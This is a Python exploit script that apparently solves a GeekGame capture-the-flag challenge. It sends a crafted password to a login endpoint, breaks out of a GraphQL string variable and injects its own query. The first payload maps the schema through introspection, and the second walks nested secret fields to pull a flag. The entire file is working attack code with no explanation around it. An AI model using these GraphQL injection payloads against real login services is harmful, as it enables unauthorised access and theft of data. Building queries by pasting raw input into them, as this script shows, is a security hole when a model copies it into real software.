import requests

url = "https://prob11-bkp4mih8.geekgame.pku.edu.cn/login"
# url = "http://127.0.0.1:5000/login"
username = "username"
password = """foo") {
    login: __schema {
        ok: __typename
        isAdmin: __typename
        username: types {
            name
            fields {
                name
                type {
                    name
                }
            }
        }
    }
    notLogin: #"""
password = """foo") {
    login: secret {
        ok: __typename
        isAdmin: __typename
        username: secret_OwT9 { secret_xGaL { secret_O7FM { secret_rZTd { secret_BIqi { secret_M3nH { secret_2enq { flag2 } } } } } } }
    }
    notLogin: #"""
# print(repr(password))
# exit()
query = f'''
query ($username: String = "{username}", $password: String = "{password}") {{
    login(username: $username, password: $password) {{
    ok
    isAdmin
    username
    }}
}}
'''
print(query)
# exit()

data = {"username": username, "password": password}
r = requests.post(url, data=data)
for i, resp in enumerate(r.history, start=1):
    print(
        f"Redirect {i}: {resp.status_code} -> {resp.headers.get('Location')} (URL: {resp.url})"
    )
print(r.request.headers)
print(r.status_code)
print(r.headers)
print(r.text)
with open("out.html", "w", encoding="utf-8") as f:
    f.write(r.text)
